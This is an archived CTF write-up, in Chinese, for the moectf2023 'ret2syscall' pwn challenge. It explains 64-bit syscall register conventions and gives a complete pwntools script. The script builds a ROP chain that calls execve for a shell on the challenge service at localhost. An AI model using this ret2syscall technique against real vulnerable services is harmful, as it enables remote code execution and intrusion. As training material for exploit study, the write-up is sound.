---
title: moectf2023 - ret2syscall
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/26/ret2syscall
published_at: '2023-09-26'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- syscall
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:d8af870dc591005006d978ada1c41c79cd98a0b44950d70414e1502f64af8f94
---

> **原文标题**：moectf2023 - ret2syscall
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/26/ret2syscall>
> **发布日期**：2023-09-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`ret2syscall`, NX on, PIE off, Canary off, RELRO partial
ghidra分析为64位程序

## 解题思路

摆明了随便打

## EXPLOIT

首先要知道64位syscall和32位syscall有什么差别:
(32位见[ctf-wiki](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/#ret2syscall))
64位syscall使用rax作为指令寄存器，这里我们使用execve
然后execve的三个参数分别放在rdi, rsi, rdx三个寄存器中
放好后执行syscall指令即可

```iseeu
from pwn import *
sh = remote('localhost', 33359)
popRax = 0x40117e
callObj = 59 # execve
popRsiRdx = 0x401182
popRdi = 0x401180
shstr = 0x404040
syscall = 0x401185
sh.sendline(b'0'*0x48 + p64(popRax) + p64(callObj) + p64(popRsiRdx) + p64(0) + p64(0) + p64(popRdi) + p64(shstr) + p64(syscall))
sh.interactive()
```

Done.
